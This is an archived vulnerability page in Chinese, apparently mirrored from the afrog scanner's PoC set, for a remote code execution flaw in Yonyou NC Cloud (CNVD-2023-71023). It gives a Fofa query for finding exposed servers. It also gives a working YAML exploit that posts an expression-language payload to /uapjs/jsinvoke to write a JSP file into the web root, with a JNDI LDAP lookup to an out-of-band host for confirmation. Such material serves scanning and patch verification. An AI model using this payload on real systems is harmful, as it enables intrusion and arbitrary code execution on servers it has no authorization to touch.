---
title: 'yonyou-nc-cloud-uapjs-rce: 用友 Yonyou NC uapjs RCE'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: yonyou-nc-cloud-uapjs-rce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-cloud-uapjs-rce.yaml
biupoc_url: https://poc.biu.life/ti/bGldC6ePTliiZIXmBucewBwSWJgcECdEJBFxY3o4LnDK-bv_DPm-Ffm9Ovj8raK07CY93Jbiwk6Gj1EFJMce6xvoErM88CY
references:
- https://www.cnblogs.com/pursue-security/p/17685176.html
- https://github.com/MzzdToT/Yongyou_NC_Cloud_upload_rce
- https://zhuanlan.zhihu.com/p/647100945
- https://rivers.chaitin.cn/vuldb/a4b6d075-63f4-4e5b-a439-94642f54263a
- https://www.cnblogs.com/spmonkey/p/17550315.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-NC-Cloud-%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-C-2023-76801.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-71023
- https://www.saury.net/1267.html
- https://cn-sec.com/archives/2303429.html
- https://stack.chaitin.com/poc/detail/4395
---

# yonyou-nc-cloud-uapjs-rce: 用友 Yonyou NC uapjs RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bGldC6ePTliiZIXmBucewBwSWJgcECdEJBFxY3o4LnDK-bv_DPm-Ffm9Ovj8raK07CY93Jbiwk6Gj1EFJMce6xvoErM88CY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yonyou-nc-cloud-uapjs-rce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: app="用友-NC-Cloud"

## PoC

```yaml
id: yonyou-nc-cloud-uapjs-rce

info:
  name: 用友 Yonyou NC uapjs RCE
  author: zan8in
  severity: critical
  verified: true
  description: |
    Fofa: app="用友-NC-Cloud"
  reference:
    - https://blog.csdn.net/qq_41904294/article/details/131456781
  tags: cnvd,cnvd2023,yonyou,nccloud,rce
  created: 2023/06/30

set:
  randstr: randomLowercase(6)
  oob: oob()
  oobDNS: oob.DNS
rules:
  r0:
    request:
      method: POST
      path: /uapjs/jsinvoke/?action=invoke
      body: |
        {"serviceName":"nc.itf.iufo.IBaseSPService","methodName":"saveXStreamConfig","parameterTypes":["java.lang.Object","java.lang.String"],"parameters":["${''.getClass().forName('javax.naming.InitialContext').newInstance().lookup('ldap://{{oobDNS}}')}","webapps/nc_web/{{randstr}}.jsp"]}
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /{{randstr}}.jsp
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-nc-cloud-uapjs-rce-用友-yonyou-nc-uapjs-rce.yaml`](../../pocs/2025/2025_yonyou-nc-cloud-uapjs-rce-用友-yonyou-nc-uapjs-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-cloud-uapjs-rce.yaml
- https://www.cnblogs.com/pursue-security/p/17685176.html
- https://github.com/MzzdToT/Yongyou_NC_Cloud_upload_rce
- https://zhuanlan.zhihu.com/p/647100945
- https://rivers.chaitin.cn/vuldb/a4b6d075-63f4-4e5b-a439-94642f54263a
- https://www.cnblogs.com/spmonkey/p/17550315.html
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-NC-Cloud-%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-C-2023-76801.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-71023
- https://www.saury.net/1267.html
- https://cn-sec.com/archives/2303429.html
- https://stack.chaitin.com/poc/detail/4395
